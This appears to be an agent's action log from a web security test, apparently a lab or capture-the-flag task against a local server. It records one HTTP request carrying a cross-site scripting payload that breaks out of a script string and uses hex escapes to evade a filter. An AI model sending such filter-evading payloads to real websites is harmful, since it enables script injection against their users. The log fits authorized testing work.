# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, verify payload passes filter and is reflected in script context","directly_call_identifier":"test_candidate_xss_payload","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"\\x58","method":"GET","query-params":"name=\";alert(\"\\x58\\x53\\x53\")//","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32778/page"}}
```

